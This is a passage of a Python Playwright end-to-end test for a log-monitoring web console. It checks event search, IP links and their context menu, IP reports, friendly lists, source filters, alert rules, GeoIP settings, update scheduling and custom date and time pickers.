            page.goto(url + "#/database?q=" + "%22failed%20password%22")
            page.wait_for_selector("tr.ev")
            check(page.locator("tr.ev").count() > 0, "full-text search finds events")
            # The Event column shows the parsed message (the last field of a
            # generator line), not the pipe-separated line it came in as.
            event_text = page.locator("tr.ev").first.locator("td:last-child").inner_text()
            check("|" not in event_text and "ailed password" in event_text, f"the Event column shows the parsed message ({event_text!r})")
            # An IP address typed as it is finds the events holding it, not a full-text syntax error.
            ip = re.search(r"\b(\d{1,3}(?:\.\d{1,3}){3})\b", " ".join(page.locator("tr.ev").all_inner_texts())).group(1)
            page.goto(url + "#/database?q=" + ip)
            for _ in range(100):  # the previous results stay until the new ones arrive
                rows = page.locator("tr.ev").all_inner_texts()
                if rows and all(ip in r for r in rows):
                    break
                time.sleep(0.1)
            check(page.locator("#db-error").is_hidden() and rows and all(ip in r for r in rows),
                  f"searching for a bare IP address ({ip}) finds only events holding it ({len(rows)} rows)")
            page.goto(url + "#/database?q=" + "%22sign-in%20failed%22")
            try:  # the previous results stay until the new ones arrive
                page.wait_for_selector('tr.ev:has-text("Sign-in failed")', timeout=10000)
            except Exception:
                pass
            rows = " ".join(page.locator("tr.ev").all_inner_texts())
            check("INTERNAL" in rows and "Sign-in failed" in rows, "a failed sign-in is in the audit log from INTERNAL")

            # The Database loads 100 events at a time, with a button (and scrolling) for more.
            page.goto(url + "#/database")
            page.locator("tr.ev").nth(99).wait_for()  # (the page changes its hash, so the earlier results stay up until these arrive)
            check(page.locator("tr.ev").count() == 100, f"the Database starts with 100 events ({page.locator('tr.ev').count()})")
            check(page.locator("#prev, #next").count() == 0, "there are no Newer and Older buttons")
            check(page.is_visible("#more"), "a Show more events button is under the table")
            page.click("#more")
            page.locator("tr.ev").nth(199).wait_for()
            ids = page.locator("tr.ev").count()
            check(ids >= 200, f"Show more events adds the next 100 ({ids} shown)")
            # An IP is a link to a search for it: hovering shows its details, clicking searches (the same page, no new tab)
            # without opening the row. Right-click (or the ContextMenu key) shows our own menu: Talos Lookup and Add to list.
            link = page.locator("tr.ev a.ip-link").first
            if link.count():
                ip = link.inner_text()
                check(link.get_attribute("href") == "#/database?q=ip%3D" + ip and not link.get_attribute("target"),
                      f"an IP is a link to the Database search for it ({ip})")
                link.hover()
                page.wait_for_selector(".ip-tip:not([hidden])")
                check("search" in page.inner_text(".ip-tip"), "hovering an IP shows its card")
                check(page.locator("tr.detail").count() == 0 or page.locator("tr.ev.open").count() == 0, "hovering an IP doesn't open the row")
                page.mouse.move(5, 5)
                pages_before = len(page.context.pages)
                link.click()
                for _ in range(50):
                    if "q=ip" in page.url and page.input_value("#q").startswith("ip="):
                        break
                    time.sleep(0.1)
                for _ in range(60):  # the earlier results stay up until the new ones arrive
                    rows = page.locator("tr.ev")
                    ok = rows.count() > 0 and all(ip in t for t in [r.inner_text() for r in rows.all()[:20]])
                    if ok:
                        break
                    time.sleep(0.1)
                check(page.input_value("#q") == "ip=" + ip and ok, f"clicking an IP searches for it: source or destination ({page.input_value('#q')})")
                check(len(page.context.pages) == pages_before, "clicking an IP opens no new tab")
                check(page.locator("tr.ev.open").count() == 0, "clicking an IP doesn't open the row")

                # Right-click: our menu, not the browser's.
                page.evaluate("() => { window.__cm = []; window.addEventListener('contextmenu', (e) => window.__cm.push(e), true); }")
                link = page.locator("tr.ev a.ip-link").first
                link.click(button="right")
                page.wait_for_selector(".ctx-menu")
                check(page.evaluate("() => window.__cm[0].defaultPrevented"), "right-clicking an IP stops the browser's own menu")
                items = page.locator('.ctx-menu [role="menuitem"]').all_inner_texts()
                check(page.get_attribute(".ctx-menu", "role") == "menu" and items == ["TALOS Lookup", "Report", "Add to list"], f"the IP menu offers Talos Lookup, Report and Add to list, in that order ({items})")
                box = page.locator(".ctx-menu").bounding_box()
                check(box["x"] >= 0 and box["y"] >= 0 and box["x"] + box["width"] <= page.viewport_size["width"] and box["y"] + box["height"] <= page.viewport_size["height"],
                      "the menu stays inside the window")
                page.keyboard.press("ArrowDown")
                check(page.evaluate("() => document.activeElement.textContent") == "Report", "arrow keys move through the menu")
                page.keyboard.press("Escape")
                check(page.locator(".ctx-menu").count() == 0 and page.evaluate("() => document.activeElement.classList.contains('ip-link')"),
                      "Esc closes the menu and returns focus to the IP")
                page.evaluate("() => { window.__cm = []; }")
                page.locator("#view-database thead th").first.click(button="right")
                check(page.evaluate("() => window.__cm.length === 1 && !window.__cm[0].defaultPrevented"), "elsewhere the page keeps the browser's menu")
                page.keyboard.press("Escape")
                link.focus()
                page.keyboard.press("Shift+F10")
                check(page.locator(".ctx-menu").count() == 1, "Shift+F10 opens the menu from the keyboard")
                page.mouse.click(5, 300)
                check(page.locator(".ctx-menu").count() == 0, "clicking outside closes the menu")
                link.focus()
                page.keyboard.press("ContextMenu")
                check(page.locator(".ctx-menu").count() == 1, "the ContextMenu key opens the menu")
                page.keyboard.press("Escape")
                # TALOS Lookup opens the lookup in a new tab (the request is stopped here, so nothing leaves the test).
                asked = []
                page.context.route("**/talosintelligence.com/**", lambda r: (asked.append(r.request.url), r.abort()))
                link.click(button="right")
                with page.context.expect_page() as popup:
                    page.click('.ctx-menu a[role="menuitem"]')
                for _ in range(30):
                    if asked:
                        break
                    time.sleep(0.1)
                check(asked == ["https://talosintelligence.com/reputation_center/lookup?search=" + ip], f"TALOS Lookup opens the lookup for the IP in a new tab ({asked})")
                popup.value.close()
                check(page.locator(".ctx-menu").count() == 0, "choosing Talos Lookup closes the menu")
                # Report: a page of its own for the address, with no place in the sidebar.
                page.goto(url + "#/database?q=" + "ip%3D" + ip)
                page.wait_for_selector("tr.ev a.ip-link")
                page.locator("tr.ev a.ip-link").first.click(button="right")
                page.click('.ctx-menu a:text-is("Report")')
                page.wait_for_selector("#view-ip-report:not([hidden])")
                check(page.inner_text("#ipr-title") == "IP Report" and page.inner_text("#ipr-ip") == ip, "Report opens the IP Report page for the address")
                check(page.locator(".ctx-menu").count() == 0, "choosing Report closes the menu")
                check(page.locator('#side a[href*="ip-report"]').count() == 0 and page.locator("#side [aria-current]").count() == 0, "the IP Report page is not in the sidebar")
                page.wait_for_selector("#ipr-line svg")
                check(page.locator("#ipr-line svg path.ipr-line").count() == 1, "a line graph shows how often the address appears")
                check(page.locator("#ipr-pie svg path, #ipr-pie svg circle").count() >= 1 and page.locator("#ipr-pie li").count() >= 1, "a pie chart shows the events by source")
                check(page.locator("#ipr-bars svg path").count() >= 1, "a bar chart shows the events by severity")
                check(page.input_value("#ipr-amount") == "24" and page.input_value("#ipr-unit") == "hours", "the interval starts at 24 hours")
                page.fill("#ipr-amount", "30"); page.select_option("#ipr-unit", "days")
                page.click('#ipr-form button[type="submit"]')
                page.wait_for_function("() => location.hash.includes('amount=30') && location.hash.includes('unit=days')")
                check("30 days" in page.inner_text("#ipr-sub"), f"the interval can be changed ({page.inner_text('#ipr-sub')})")
                page.fill("#ipr-amount", "0"); page.click('#ipr-form button[type="submit"]')
                check("whole number" in page.inner_text("#ipr-note"), "a bad interval is explained")
                page.fill("#ipr-amount", "5"); page.select_option("#ipr-unit", "minutes")
                page.wait_for_function("() => location.hash.includes('unit=minutes')")
                page.wait_for_selector("#ipr-line svg, #ipr-line p")
                page.goto(url + "#/ip-report")
                page.wait_for_selector("#view-dashboard:not([hidden])")
                check(True, "the report page without an address returns to the dashboard")
                # Add to list.
                page.goto(url + "#/intel/friendlies")
                page.wait_for_selector("#fr-name")
                page.goto(url + "#/database?q=" + "ip%3D" + ip)
                page.wait_for_selector("tr.ev a.ip-link")
                page.locator("tr.ev a.ip-link").first.click(button="right")
                page.click('.ctx-menu button[role="menuitem"]')
                page.wait_for_selector("#dlg-addip[open]")
                check(page.inner_text("#addip-title") == f"Add {ip} to a list", "Add to list opens a dialog titled for the address")
                page.wait_for_selector("#addip-lists a")
                check("Intel" in page.inner_text("#addip-lists") and page.is_hidden("#addip-ok"), "with no lists the dialog points to the Intel page")
                page.keyboard.press("Escape")
                check(page.locator("#dlg-addip[open]").count() == 0, "Esc closes the dialog")
                page.goto(url + "#/intel/friendlies")
                page.wait_for_selector("#fr-name")
                for nm in ("Trusted", "Scanners"):
                    page.fill("#fr-name", nm)
                    page.click('#fr-new button[type="submit"]')
                    page.wait_for_selector(f'.fr-list h3:text-is("{nm}")')
                page.goto(url + "#/database?q=" + "ip%3D" + ip)
                page.wait_for_selector("tr.ev a.ip-link")
                page.locator("tr.ev a.ip-link").first.click(button="right")
                page.click('.ctx-menu button[role="menuitem"]')
                page.wait_for_selector("#addip-lists input")
                check(page.locator("#addip-lists input").count() == 2 and "0 entries" in page.inner_text("#addip-lists"), "the dialog lists each friendly list with its entry count")
                page.check('#addip-lists label:has-text("Scanners") input')
                page.fill("#addip-note", "seen in tests")
                page.click("#addip-ok")
                page.wait_for_selector("#addip-msg.ok")
                check(page.inner_text("#addip-msg") == f"Added {ip} to Scanners.", "adding shows a confirmation")
                page.click("#addip-cancel")
                page.goto(url + "#/intel/friendlies")
                page.wait_for_selector(".fr-entries li")
                check(page.locator('.fr-list:has(h3:text-is("Scanners")) .fr-entries li .mono').all_inner_texts() == [ip]
                      and page.locator('.fr-list:has(h3:text-is("Scanners")) .fr-entries li').first.get_attribute("title") == "seen in tests",
                      "the address (with its note) is on the chosen list on the Intel page")
                page.goto(url + "#/database?q=" + "ip%3D" + ip)
                page.wait_for_selector("tr.ev a.ip-link")
                page.locator("tr.ev a.ip-link").first.click(button="right")
                page.click('.ctx-menu button[role="menuitem"]')
                page.wait_for_selector("#addip-lists input")
                page.check('#addip-lists label:has-text("Scanners") input')
                page.click("#addip-ok")
                page.wait_for_selector("#addip-msg.bad")
                check("already" in page.inner_text("#addip-msg") and page.locator("#dlg-addip[open]").count() == 1, "a duplicate shows an error and the dialog stays open")
                page.keyboard.press("Escape")
                for nm in ("Trusted", "Scanners"):  # leave the Intel page as the later checks expect
                    page.goto(url + "#/intel/friendlies")
                    page.wait_for_selector(f'.fr-list h3:text-is("{nm}")')
                    page.locator(f'.fr-list:has(h3:text-is("{nm}")) .btn-danger').click()
                    page.click("#c-ok")
                    page.wait_for_selector(f'.fr-list h3:text-is("{nm}")', state="detached")
                page.goto(url + "#/database")
                page.wait_for_selector("tr.ev")
            else:
                check(False, "the Database shows a public IP as a link")
            # Field terms beside the words, the format the search box is meant to take.
            page.fill("#q", "source=INTERNAL")
            page.press("#q", "Enter")
            sources = set()
            for _ in range(100):  # the earlier results stay up until the new ones arrive
                page.wait_for_selector("tr.ev")
                sources = {t.strip() for t in page.locator("tr.ev td:nth-child(3)").all_inner_texts()}
                if sources == {"INTERNAL"}:
                    break
                time.sleep(0.1)
            check(page.is_hidden("#db-error") and sources == {"INTERNAL"}, f"a source=INTERNAL term narrows the search ({sources})")
            page.fill("#q", "severity=high,critical ip=198.51.100.141,203.0.113.7")
            page.press("#q", "Enter")
            page.wait_for_selector("#summary:not(:empty)")
            check(page.is_hidden("#db-error"), "a search with several field terms and comma lists is accepted")
            page.fill("#q", "")
            page.press("#q", "Enter")
            page.wait_for_selector("tr.ev")

            # The Source filter is a multi-select: tick several sources and the search covers all of them.
            all_srcs = page.evaluate("fetch('/api/v1/sources').then(r => r.json())")
            all_srcs = all_srcs.get("sources", all_srcs) if isinstance(all_srcs, dict) else all_srcs
            ids_by_name = {x["name"]: x["id"] for x in all_srcs}
            pair = ["INTERNAL", "Log generator"]
            shown_sources = lambda: {t.strip() for t in page.locator("tr.ev td:nth-child(3)").all_inner_texts()}

            def wait_sources(want, what):
                got = set()
                for _ in range(100):  # the earlier results stay up until the new ones arrive
                    page.wait_for_selector("tr.ev")
                    got = shown_sources()
                    if got == want:
                        break
                    time.sleep(0.1)
                check(got == want, f"{what} ({got})")

            page.goto(url + "#/database")
            page.wait_for_selector("tr.ev")
            if page.is_hidden("#filters"):
                page.click("#filters-btn")
            check(page.inner_text("#f-source-btn").strip() == "All sources", "the Source filter starts on All sources")
            page.click("#f-source-btn")
            page.wait_for_selector(".msel-pop")
            check(page.get_attribute("#f-source-btn", "aria-expanded") == "true", "opening the Source list says so to assistive tech")
            for n in pair:
                page.locator(".msel-list label", has_text=re.compile("^" + re.escape(n) + "$")).locator("input").check()
            check(page.inner_text("#f-source-btn").strip() == "2 sources", "two ticked sources read '2 sources'")
            check(all(n in (page.get_attribute("#f-source-btn", "aria-label") or "") for n in pair), "the button's label names the chosen sources")
            wait_sources(set(pair), "ticking two sources shows only events from those two")
            page.keyboard.press("Escape")
            check(page.locator(".msel-pop").count() == 0, "Escape closes the Source list")
            check(page.evaluate("document.activeElement.id") == "f-source-btn", "Escape returns focus to the Source button")
            check(page.locator("#filter-count").inner_text() == "1", "the filters badge counts the Source filter once")
            want_ids = ",".join(str(i) for i in sorted(ids_by_name[n] for n in pair))
            hash_ids = sorted(re.search(r"source=([^&]+)", urllib.parse.unquote(page.evaluate("location.hash"))).group(1).split(","), key=int)
            check(",".join(hash_ids) == want_ids, f"the choice is kept in the address ({page.evaluate('location.hash')})")
            page.reload()
            page.wait_for_selector("#f-source-btn")
            check(page.inner_text("#f-source-btn").strip() == "2 sources", "the choice survives a reload")
            wait_sources(set(pair), "after a reload the search is still limited to the two sources")
            # Deep links: one id (as other pages make), a comma list, and a repeated parameter.
            page.goto(url + f"#/database?source={ids_by_name['Log generator']}")
            page.reload()
            page.wait_for_selector("tr.ev")
            check(page.inner_text("#f-source-btn").strip() == "Log generator", "a link with source=<id> shows that source's name")
            wait_sources({"Log generator"}, "a link with one source id shows only that source")
            page.goto(url + f"#/database?source={ids_by_name['INTERNAL']}&source={ids_by_name['Log generator']}")
            page.reload()
            page.wait_for_selector("tr.ev")
            try:
                page.locator("#f-source-btn", has_text="2 sources").wait_for(timeout=10000)
            except Exception:
                pass
            check(page.inner_text("#f-source-btn").strip() == "2 sources", "a link with the source parameter twice selects both")
            # Keyboard: ArrowDown opens, arrows move, Space toggles, Tab leaves.
            page.click("#f-source-btn")
            page.keyboard.press("Escape")
            page.focus("#f-source-btn")
            page.keyboard.press("ArrowDown")
            page.wait_for_selector(".msel-pop")
            page.keyboard.press("ArrowDown")
            moved = page.evaluate("document.activeElement.tagName + ':' + document.activeElement.type")
            check(page.evaluate("!!document.activeElement.closest('.msel-pop')"), f"the arrow keys move inside the Source list ({moved})")
            page.keyboard.press("Tab")
            check(page.locator(".msel-pop").count() == 0, "Tab leaves the Source list and closes it")
            check(page.evaluate("document.activeElement.id") != "f-source-btn", "Tab moves focus on from the Source button")
            page.focus("#f-source-btn")
            page.keyboard.press("Enter")
            page.wait_for_selector(".msel-pop")
            page.click(".msel-head .btn:has-text('Clear')")
            check(page.inner_text("#f-source-btn").strip() == "All sources", "Clear goes back to All sources")
            page.locator(".msel-list input").first.focus()
            page.keyboard.press("Space")
            check(page.locator(".msel-list input:checked").count() == 1, "Space ticks the focused source")
            check(page.inner_text("#f-source-btn").strip() != "All sources", "one ticked source shows its name")
            page.mouse.click(5, 300)  # outside
            check(page.locator(".msel-pop").count() == 0, "clicking outside closes the Source list")
            page.click("#f-source-btn")
            page.click(".msel-head .btn:has-text('Clear')")
            page.keyboard.press("Escape")
            for _ in range(50):
                if "source=" not in page.evaluate("location.hash"):
                    break
                time.sleep(0.1)
            check("source=" not in page.evaluate("location.hash"), "clearing the Source filter takes it out of the address")
            page.goto(url + "#/database")
            page.wait_for_selector("tr.ev")

            # Dragging the | between two column headers resizes the columns,
            # with a real mouse (the Database table sizes its columns with <col>s).
            first = page.locator("table.events thead th").first
            w0 = first.bounding_box()["width"]
            # Measure the grip once the layout has settled: a drag aimed at a
            # position that is still moving grabs nothing ("156px to 156px").
            grip_loc = first.locator(".col-grip")
            grip, prev = None, None
            for _ in range(40):
                grip = grip_loc.bounding_box()
                if grip == prev:
                    break
                prev = grip
                page.wait_for_timeout(100)
            w0 = first.bounding_box()["width"]
            x, y = grip["x"] + grip["width"] / 2, grip["y"] + grip["height"] / 2
            page.mouse.move(x, y)
            page.mouse.down()
            page.mouse.move(x + 40, y, steps=5)
            page.mouse.up()
            w1 = first.bounding_box()["width"]
            check(abs(w1 - w0 - 40) < 3, f"dragging a column divider resizes the column ({w0:.0f}px to {w1:.0f}px)")

            # A rule on how much one source sends: the form drops the search and
            # grouping, asks for a source (no "any"), and the list reads it back.
            page.goto(url + "#/alerts?tab=rules")
            page.wait_for_selector("#rules-body tr")
            page.click("#add-rule")
            page.select_option("#r-kind", "volume_under")
            check(not page.is_visible("#r-query") and not page.is_visible("#r-group"), "a volume rule hides the search and grouping")
            check(page.locator("#r-source option", has_text="Any source").count() == 0, "a volume rule must name a source")
            page.fill("#r-name", "Source went quiet")
            page.fill("#r-threshold", "1")
            page.fill("#r-window", "15")
            page.click("#r-save")
            page.locator("#rules-body tr", has_text="Source went quiet").wait_for()
            sentence = page.locator("#rules-body tr", has_text="Source went quiet").locator(".rule-sentence").inner_text()
            check("sends fewer than 1 event in 15 minutes" in sentence, f"the rule list reads a volume rule back ({sentence!r})")

            # A rule on repeated events by one user: the form asks what is the same, hides the search and
            # grouping, and the list reads it back.
            page.click("#add-rule")
            page.select_option("#r-kind", "repeat")
            check(page.is_visible("#r-same") and not page.is_visible("#r-query") and not page.is_visible("#r-group"),
                  "a repeat rule asks what is the same and hides the search and grouping")
            check(not page.is_visible("#r-keywords"), "the keywords box is hidden while the same severity is chosen")
            page.select_option("#r-same", "repeat_keyword")
            check(page.is_visible("#r-keywords"), "choosing the same keyword shows the keywords box")
            page.fill("#r-name", "Same keyword again")
            page.fill("#r-keywords", "denied, failed, blocked")
            page.fill("#r-threshold", "5")
            page.fill("#r-window", "10")
            page.click("#r-save")
            page.locator("#rules-body tr", has_text="Same keyword again").wait_for()
            sentence = page.locator("#rules-body tr", has_text="Same keyword again").locator(".rule-sentence").inner_text()
            check("User has 5+ events with the same keyword in 10 min" in sentence and "denied, failed, blocked" in sentence,
                  f"the rule list reads a repeat rule back ({sentence!r})")

            # The built-in "Improbable travel" rule reads as a sentence about speed, and its form asks for a speed.
            row = page.locator("#rules-body tr", has_text="Improbable travel")
            row.wait_for()
            sentence = row.locator(".rule-sentence").inner_text()
            check("same user signs in from places too far apart" in sentence and "faster than 900 km/h" in sentence,
                  f"the rule list reads the improbable travel rule ({sentence!r})")
            check(row.locator("button", has_text="Delete").count() == 0, "the improbable travel rule has no Delete button")
            row.locator("button", has_text="Edit").click()
            page.wait_for_selector("#dlg-rule[open]")
            check("Fastest believable travel (km/h)" in page.inner_text("#r-threshold-label"), "the improbable travel form asks for a speed")
            check(not page.is_visible("#r-window") and not page.is_visible("#r-group") and not page.is_visible("#r-kind"),
                  "the improbable travel form hides the window, grouping and kind")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-rule", state="hidden")
            page.click("#add-rule")
            page.wait_for_selector("#dlg-rule[open]")
            check(page.is_visible("#r-window") and page.is_visible("#r-group") and "At least" in page.inner_text("#r-threshold-label"),
                  "a new rule's form is unchanged after the improbable travel one")
            check("source" in page.eval_on_selector_all("#r-group option", "o => o.map(x => x.value)"), "a rule can be counted for each source")
            page.keyboard.press("Escape")
            page.wait_for_selector("#dlg-rule", state="hidden")

            # System > IP locations: on by default; the download address here is unreachable, so it says so and the page works.
            page.goto(url + "#/system")
            page.wait_for_selector("#geo-enabled")
            page.wait_for_selector("#geo-panel :has-text('Download DB-IP location data')")
            check(page.is_checked("#geo-enabled") and "Download DB-IP location data" in page.inner_text("#geo-panel"), "IP locations start on, with a DB-IP download switch")
            check(page.locator('#geo-panel a[href="https://db-ip.com"]').count() == 1, "the IP locations panel credits DB-IP with a link")
            page.wait_for_selector("#geo-status:has-text('Couldn')", timeout=20000)
            # A retry may already be under way ("Downloading…") when this looks; either way nothing has been downloaded.
            geo_status = page.inner_text("#geo-status")
            check("Couldn't download" in geo_status and ("Not downloaded yet" in geo_status or "Downloading" in geo_status),
                  f"with the download unreachable the panel says so ({page.inner_text('#geo-status')!r})")
            page.click("#geo-check")
            page.wait_for_selector("#geo-check:not([disabled])", timeout=30000)
            check("Couldn't download" in page.inner_text("#geo-msg"), "Check now reports the failure in plain words")
            page.uncheck("#geo-enabled")
            page.wait_for_selector("#geo-status:text-matches('^Off')")
            check(page.is_disabled("#geo-check"), "turning IP locations off disables Check now")
            page.reload()
            page.wait_for_selector("#geo-status:text-matches('^Off')")
            check(not page.is_checked("#geo-enabled"), "the IP locations switch is kept")
            page.check("#geo-enabled")
            page.wait_for_selector("#geo-status:not(:text-matches('^Off'))")
            # An address with no location says why.
            page.goto(url + "#/database")
            page.locator("tr.ev").first.wait_for()
            pub = page.locator("tr.ev a.ip-link", has_text=re.compile(r"^(?!10\.|192\.168\.|172\.|127\.)")).first
            if pub.count():
                pub.hover()
                page.wait_for_selector(".ip-tip:not([hidden])")
                tip = page.inner_text(".ip-tip")
                check("isn't set up" in tip and "DB-IP" not in tip, f"an address without a location says GeoIP isn't set up ({tip!r})")
                page.mouse.move(5, 5)

            # System > Software update: the release channel is Stable until Beta is chosen (and confirmed).
            page.goto(url + "#/system")
            page.wait_for_selector("#update-channel")
            check(page.get_attribute('[data-channel="stable"]', "aria-pressed") == "true" and page.get_attribute('[data-channel="beta"]', "aria-pressed") == "false",
                  "the release channel starts on Stable")
            page.click('[data-channel="beta"]')
            page.wait_for_selector("#dlg-confirm[open]")
            check("Beta" in page.inner_text("#c-title"), "choosing Beta asks first")
            page.click("#c-ok")
            page.wait_for_selector('[data-channel="beta"][aria-pressed="true"]')
            page.reload()
            page.wait_for_selector('[data-channel="beta"][aria-pressed="true"]')
            page.click('[data-channel="stable"]')  # going back to Stable needs no confirmation
            page.wait_for_selector('[data-channel="stable"][aria-pressed="true"]')
            check(True, "the release channel is kept, and Stable can be chosen again")

            # System > Automatic updates: schedules of days and times, saved and kept.
            page.goto(url + "#/system")
            page.wait_for_selector("#au-rows input")
            check(not page.is_checked("#au-enabled") and page.is_checked("#au-backup") and page.is_checked("#au-hold") and page.locator("#au-rows input").count() == 1,
                  "automatic updates start off, with a backup first, holding for alerts, and one time")
            # Tick boxes and switches are drawn by the page, not the browser.
            check(page.evaluate("getComputedStyle(document.getElementById('au-enabled')).appearance") == "none",
                  "tick boxes are the page's own, not the browser's")
            check(page.evaluate("getComputedStyle(document.querySelector('.switch .track')).borderTopWidth") != "0px",
                  "switches are the page's own: the track has an outline")
            page.check("#au-enabled")
            page.uncheck("#au-hold")
            row = page.locator(".au-row").nth(0)
            check(all(row.locator(f'[data-day="{d}"]').get_attribute("aria-pressed") == "true" for d in "0123456"), "a new schedule starts with every day picked")
            for d in ("0", "6"):
                row.locator(f'[data-day="{d}"]').click()
            # The time field is the page's own picker: click an hour, then a minute (the value stays 24-hour HH:MM).
            check(page.locator('input[type="time"], input[type="date"]').count() == 0, "no native date or time fields are on the System page")
            row.locator(".dp-btn").nth(0).click()
            page.wait_for_selector("#dp-pop .dp-opt")
            check(page.is_visible("#dp-pop") and page.get_attribute("#dp-pop", "role") == "dialog" and page.locator('#dp-pop [role="listbox"]').count() >= 2
                  and page.locator('#dp-pop [aria-label="Hours"] [aria-selected="true"]').count() == 1, "the time picker opens with the hour listbox showing the current hour")
            page.locator('#dp-pop [aria-label="Hours"] .dp-opt[data-v="4"]').click()
            page.locator('#dp-pop [aria-label="Minutes"] .dp-opt[data-v="15"]').click()
            page.keyboard.press("Escape")
            check(row.locator("input").nth(0).input_value() == "04:15" and not page.is_visible("#dp-pop"), "picking an hour and a minute sets 04:15 and Escape closes the picker")
            check(page.evaluate("document.activeElement === document.querySelector('.au-row input')"), "Escape returns focus to the time field")
            page.click("#au-add")
            row2 = page.locator(".au-row").nth(1)
            for d in "12345":
                row2.locator(f'[data-day="{d}"]').click()
            row2.locator("input").nth(0).fill("06:00")
            row2.locator("[data-add-time]").click()
            row2.locator("input").nth(1).fill("22:45")
            check(page.locator(".au-row").count() == 2 and row2.locator("input").count() == 2, "a second schedule with two times can be added")
            # Keyboard: Down then Enter in the hour list moves the hour on by one; typing an out-of-range time is refused.
            row2.locator(".dp-btn").nth(1).click()
            page.keyboard.press("ArrowDown"); page.keyboard.press("Enter")
            page.keyboard.press("Escape")
            check(row2.locator("input").nth(1).input_value() == "23:45", f"the time picker works from the keyboard ({row2.locator('input').nth(1).input_value()})")
            row2.locator("input").nth(1).fill("25:61"); row2.locator("input").nth(1).press("Tab")
            check(row2.locator("input").nth(1).get_attribute("aria-invalid") == "true", "25:61 is refused as a time")
            row2.locator("input").nth(1).fill("9:05"); row2.locator("input").nth(1).press("Tab")
            check(row2.locator("input").nth(1).input_value() == "09:05" and row2.locator("input").nth(1).get_attribute("aria-invalid") is None, "typing 9:05 is accepted and tidied to 09:05")
            row2.locator("input").nth(1).fill("22:45"); row2.locator("input").nth(1).press("Tab")
            page.click("#au-save")
            page.wait_for_selector("#au-msg:not([hidden])")
            msg = page.inner_text("#au-msg")
            check("Saved" in msg and "04:15" in msg and "06:00, 22:45" in msg and "Sat, Sun" in msg, f"the update schedule saves ({msg!r})")
            page.reload()
            page.wait_for_selector("#au-rows input")
            check(page.is_checked("#au-enabled") and not page.is_checked("#au-hold") and page.locator(".au-row").count() == 2 and
                  page.locator(".au-row").nth(0).locator('[data-day="1"]').get_attribute("aria-pressed") == "true" and
                  page.locator(".au-row").nth(0).locator('[data-day="6"]').get_attribute("aria-pressed") == "false" and
                  page.locator(".au-row").nth(1).locator("input").count() == 2,
                  "the update schedule is kept after a reload")
            check(page.locator(".au-row").nth(0).locator("input").nth(0).input_value() == "04:15" and page.locator(".au-row").nth(1).locator("input").nth(0).input_value() == "06:00"
                  and page.locator(".au-row").nth(1).locator("input").nth(1).input_value() == "22:45", "the saved times come back as the same HH:MM after a reload")
            page.locator(".au-row").nth(1).get_by_text("Remove schedule").click()
            check(page.locator(".au-row").count() == 1, "a schedule can be removed")
            row.locator('[data-day="1"]').click()
            row.locator('[data-day="2"]').click()
            row.locator('[data-day="3"]').click()
            row.locator('[data-day="4"]').click()
            row.locator('[data-day="5"]').click()
            page.click("#au-save")
            page.wait_for_selector("#au-msg:not([hidden])")
            check("at least one day" in page.inner_text("#au-msg"), "a schedule with no day picked is refused")
            for d in "0123456":
                row.locator(f'[data-day="{d}"]').click()
            page.click("#au-save")
            page.wait_for_selector("#au-msg:has-text('Every day')")
            check(all(page.locator(".au-row").nth(0).locator(f'[data-day="{d}"]').get_attribute("aria-pressed") == "true" for d in "0123456"),
                  "picking all seven days keeps them all picked after saving")
            page.locator(".au-row").nth(0).locator("[data-add-time]").click()
            page.locator(".au-row").nth(0).locator("[data-add-time]").click()
            check(page.locator(".au-row").nth(0).locator("input").count() == 3, "times can be added to a schedule")

            # Date picker: Reports > Make a report > Choose dates, the Database date range, and inside a modal dialog.
            page.goto(url + "#/reports")
            page.wait_for_selector("#rep-period")
            page.select_option("#rep-period", "custom")
            check(page.locator('input[type="date"], input[type="time"]').count() == 0, "no native date or time fields are on the page")
            page.click("#rep-from + .dp-btn")
            check(page.is_visible("#dp-pop") and page.get_attribute("#dp-pop", "role") == "dialog" and page.get_attribute("#rep-from", "aria-haspopup") == "dialog"
                  and page.get_attribute("#rep-from", "aria-expanded") == "true", "the date picker opens from the calendar button")
            check(page.locator("#dp-pop .dp-day").count() == 42 and page.locator('#dp-pop .dp-day[aria-current="date"]').count() == 1, "it shows six weeks and marks today")
            page.locator("#dp-pop .dp-day:not(.out)").nth(9).click()
            v = page.input_value("#rep-from")
            check(re.fullmatch(r"\d{4}-\d{2}-10", v) is not None and not page.is_visible("#dp-pop"), f"clicking a day fills the field as YYYY-MM-DD and closes ({v})")
            check(page.evaluate("document.activeElement.id") == "rep-from", "focus goes back to the field after a pick")
            page.click("#rep-from + .dp-btn")
            page.keyboard.press("ArrowRight"); page.keyboard.press("Enter")
            check(page.input_value("#rep-from") == v[:-2] + "11", f"arrow keys and Enter pick a day ({page.input_value('#rep-from')})")
            page.click("#rep-from + .dp-btn")
            page.keyboard.press("PageDown"); page.keyboard.press("Enter")
            y, mo = int(v[:4]), int(v[5:7])
            y, mo = (y + 1, 1) if mo == 12 else (y, mo + 1)
            check(page.input_value("#rep-from") == f"{y:04d}-{mo:02d}-11", f"PageDown moves a month ({page.input_value('#rep-from')})")
            page.fill("#rep-from", "2026-03-05"); page.press("#rep-from", "Tab")
            check(page.input_value("#rep-from") == "2026-03-05" and page.get_attribute("#rep-from", "aria-invalid") is None, "a typed ISO date is accepted")
            page.click("#rep-from + .dp-btn")
            check(page.inner_text("#dp-pop .dp-title") == "March 2026" and page.locator('#dp-pop [aria-selected="true"]').get_attribute("role") == "gridcell"
                  and page.locator('#dp-pop .dp-day.sel').get_attribute("aria-label").endswith("March 5, 2026"), "the picker opens on the typed date, marked selected with a full-date label")
            page.click('#dp-pop [aria-label="Next month"]')
            check(page.inner_text("#dp-pop .dp-title") == "April 2026", "the next-month button moves on")
            page.click('#dp-pop [aria-label="Previous month"]'); page.click('#dp-pop [aria-label="Previous month"]')
            check(page.inner_text("#dp-pop .dp-title") == "February 2026", "the previous-month button moves back")
            page.click("#dp-pop .dp-title"); page.locator("#dp-pop .dp-cell").nth(5).click()
            check(page.inner_text("#dp-pop .dp-title") == "June 2026", "the title opens a month grid; a month opens its days")
            page.click("#dp-pop .dp-title"); page.click("#dp-pop .dp-title"); page.locator("#dp-pop .dp-cell", has_text="2024").click()
            page.locator("#dp-pop .dp-cell").nth(0).click()
            check(page.inner_text("#dp-pop .dp-title") == "January 2024", "month then year pickers jump to another year")
            page.keyboard.press("Escape")
            check(not page.is_visible("#dp-pop") and page.evaluate("document.activeElement.id") == "rep-from" and page.input_value("#rep-from") == "2026-03-05",
                  "Escape closes the picker, keeps the value and returns focus")
            page.click("#rep-from + .dp-btn"); page.mouse.click(5, 300)
